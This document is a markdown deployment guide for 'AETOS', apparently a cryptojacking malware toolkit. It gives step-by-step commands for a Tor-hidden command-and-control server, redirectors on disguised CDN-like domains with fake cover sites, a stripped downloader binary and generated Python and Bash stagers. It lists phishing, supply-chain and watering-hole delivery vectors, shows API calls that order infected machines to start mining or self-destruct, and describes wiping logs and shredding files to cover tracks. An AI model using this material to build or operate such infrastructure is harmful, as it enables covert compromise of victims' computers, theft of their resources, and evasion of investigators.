# AETOS — Full Deployment Guide

## Table of Contents

1. [Infrastructure Overview](#1-infrastructure-overview)
2. [C2 Server Deployment](#2-c2-server-deployment)
3. [Redirector Deployment](#3-redirector-deployment)
4. [Downloader Compilation](#4-downloader-compilation)
5. [Stager Generation](#5-stager-generation)
6. [Operational Procedures](#6-operational-procedures)
7. [Burn & Rotate](#7-burn--rotate)

---

## 1. Infrastructure Overview

### Minimum Infrastructure

| Component       | Count | Specs                        | Purpose                    |
|----------------|-------|------------------------------|----------------------------|
| C2 Server      | 1     | 2 CPU, 4GB RAM, 40GB SSD    | Tor hidden service, DB     |
| Redirector     | 2+    | 1 CPU, 1GB RAM, 20GB SSD    | Disposable HTTPS proxies   |
| Build Host     | 1     | 2 CPU, 2GB RAM               | Downloader compilation     |

### Network Flow

```
Target → Redirector (HTTPS/443) → Tor → C2 (.onion:8443)
```

The C2 server's IP is **never** exposed. Agents only communicate with redirector IPs/domains.

---

## 2. C2 Server Deployment

### Automated Deployment

```bash
# On a fresh Debian 12+ / Ubuntu 22.04+ server
# This server should ONLY be accessed via Tor

cd AETOS/c2
chmod +x deploy_c2.sh
sudo ./deploy_c2.sh
```

The script will:
- Install PostgreSQL, Python 3.11+, Tor
- Create the database and user
- Generate all cryptographic secrets (PSK, JWT, passwords)
- Configure Tor Hidden Service
- Deploy the C2 as a systemd service
- Output all credentials (save them securely)

### Manual Deployment

```bash
# 1. Install prerequisites
sudo apt install python3 python3-pip python3-venv postgresql tor gcc g++

# 2. Configure PostgreSQL
sudo -u postgres createuser aetos
sudo -u postgres createdb aetos_c2 -O aetos
sudo -u postgres psql -c "ALTER USER aetos PASSWORD 'YOUR_DB_PASSWORD';"

# 3. Set up Python environment
cd AETOS/c2
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt

# 4. Configure environment variables
export AETOS_DB_URL="postgresql+asyncpg://aetos:YOUR_DB_PASSWORD@127.0.0.1:5432/aetos_c2"
export AETOS_AGENT_PSK="$(openssl rand -hex 32)"
export AETOS_JWT_SECRET="$(openssl rand -hex 32)"
export AETOS_OP_USER="operator"
export AETOS_OP_PASS="$(openssl rand -hex 16)"

# 5. Configure Tor Hidden Service
sudo tee /etc/tor/torrc <<EOF
SocksPort 0
HiddenServiceDir /var/lib/tor/aetos_hidden_service
HiddenServicePort 8443 127.0.0.1:8443
EOF
sudo systemctl restart tor

# Wait for .onion address
sleep 15
cat /var/lib/tor/aetos_hidden_service/hostname

# 6. Start the C2 server
python -m uvicorn server:app --host 127.0.0.1 --port 8443
```

### Verify C2

```bash
# Check service status
sudo systemctl status aetos-c2

# View logs
tail -f /opt/aetos_c2/data/aetos_c2.log

# Access dashboard via Tor Browser
# http://<your-onion-address>:8443/
```

---

## 3. Redirector Deployment

Deploy at least 2 redirectors for resilience. Each should be on a different VPS provider/region.

### Automated Deployment

```bash
# On a fresh VPS with a domain pointing to its IP

cd AETOS/redirector
chmod +x setup_redirector.sh
sudo ./setup_redirector.sh \
    --domain cdn-assets-01.example.com \
    --onion YOUR_C2_ONION_ADDRESS.onion \
    --email admin@example.com
```

### What it deploys:
- **Nginx** reverse proxy with TLS (Let's Encrypt)
- **Tor** client for routing to C2
- **socat** bridge (Tor SOCKS → TCP)
- **Cover website** (fake analytics company page)
- **Fail2Ban** for SSH brute force protection
- **UFW** firewall

### Verify Redirector

```bash
# Should return the cover website
curl -s https://cdn-assets-01.example.com/

# Agent API should be proxied (will return fallback if C2 is setting up)
curl -s https://cdn-assets-01.example.com/api/v2/telemetry/checkin
```

---

## 4. Downloader Compilation

### Update Configuration

Before compiling, update `downloader/include/config.h`:

```cpp
// Replace with your actual redirector addresses
inline const std::vector<std::string> REDIRECTORS = {
    "cdn-assets-01.example.com:443",
    "static-media-02.example.net:443",
};

// Replace with the PSK from C2 deployment output
constexpr const char* AGENT_PSK = "YOUR_PSK_FROM_C2_DEPLOYMENT";

// Set your campaign ID
constexpr const char* CAMPAIGN_ID = "AETOS-OP-001";
```

### Compile

```bash
# On a Linux build host
cd AETOS/downloader
chmod +x build.sh

# Install build dependencies
sudo apt install build-essential cmake libssl-dev libcurl4-openssl-dev

# Build release binary
./build.sh release

# Output: build/aetos_downloader
```

### Verify Binary

```bash
# Check binary properties
file build/aetos_downloader
# Expected: ELF 64-bit LSB executable, x86-64, statically linked, stripped

# Verify no debug symbols
readelf -S build/aetos_downloader | grep debug
# Expected: no output

# Check file size (should be <1MB for a well-optimized build)
ls -lh build/aetos_downloader
```

---

## 5. Stager Generation

### Generate Python Stager

```bash
# URL should point to where you'll host the downloader binary
# (usually on one of your redirectors or a separate file host)
cd AETOS/stager

python3 generate_stager.py \
    --url https://cdn-assets-01.example.com/update.bin \
    --format python \
    --output stager.py

# Verify it's unique
python3 generate_stager.py \
    --url https://cdn-assets-01.example.com/update.bin \
    --format python \
    --batch 5 \
    --output-dir ./batch/ \
    --verify
```

### Generate Bash Stager

```bash
python3 generate_stager.py \
    --url https://cdn-assets-01.example.com/update.bin \
    --format bash \
    --output stager.sh
```

### Delivery

Stagers need to be executed on the target. Common vectors:
- Phishing email with attached Python script
- Compromised web server dropper
- Supply chain insertion
- Watering hole

---

## 6. Operational Procedures

### Dashboard Access

Access the operator dashboard via **Tor Browser only**:

```
http://<onion-address>:8443/
```

Login with the credentials from deployment output.

### Issuing Tasks

Via the dashboard UI or API:

```bash
# Start mining on all active agents
# (via Tor Browser's proxy)
curl -X POST http://<onion>:8443/api/operator/broadcast \
    -H "Authorization: Bearer <JWT_TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{"task_type": "START_MINING", "parameters": {"max_cpu_usage": 50}}'

# Self-destruct a specific agent
curl -X POST http://<onion>:8443/api/operator/task \
    -H "Authorization: Bearer <JWT_TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{"agent_id": "AGENT_ID", "task_type": "SELF_DESTRUCT"}'
```

### Monitoring

```bash
# C2 logs
tail -f /opt/aetos_c2/data/aetos_c2.log

# Tor logs
tail -f /var/log/tor/notices.log

# Redirector logs (on redirector VPS)
tail -f /var/log/nginx/redirector_access.log
```

---

## 7. Burn & Rotate

### Rotating a Redirector

When a redirector is suspected compromised:

```bash
# 1. On the suspect redirector VPS
# Wipe logs and configuration
sudo rm -rf /var/log/nginx/*
sudo rm -rf /etc/nginx/sites-available/aetos_redirector
sudo shred -vfz -n 5 /etc/systemd/system/aetos-bridge.service
sudo systemctl stop aetos-bridge nginx tor

# 2. Deploy a new VPS
# 3. Run setup_redirector.sh on the new VPS
# 4. Update the downloader's config.h with the new redirector address
# 5. Recompile the downloader
# 6. Destroy the old VPS (via provider's dashboard)
```

### Rotating the C2

This is a last resort because it requires re-keying all agents.

```bash
# 1. Export agent database
pg_dump -U aetos aetos_c2 > backup.sql

# 2. Deploy new C2 on a fresh server
# 3. Import the database
# 4. Generate new Tor hidden service (new .onion)
# 5. Update all redirectors with the new .onion address
# 6. Destroy the old C2 VPS
```

### Emergency: Self-Destruct All Agents

```bash
# Via API — broadcast self-destruct to all active agents
curl -X POST http://<onion>:8443/api/operator/broadcast \
    -H "Authorization: Bearer <JWT_TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{"task_type": "SELF_DESTRUCT"}'
```

---

## Security Checklist

- [ ] C2 server only accessible via Tor
- [ ] Agent PSK is unique per campaign
- [ ] Redirector domains use CDN-like names
- [ ] Cover websites are plausible
- [ ] Firewall rules restrict all non-essential ports
- [ ] SSH uses key-based auth only (no passwords)
- [ ] Logs are rotated and can be securely wiped
- [ ] Downloader binary is stripped of all debug symbols
- [ ] Multiple redirectors deployed for resilience
- [ ] GeoIP blocking configured on redirectors (optional)
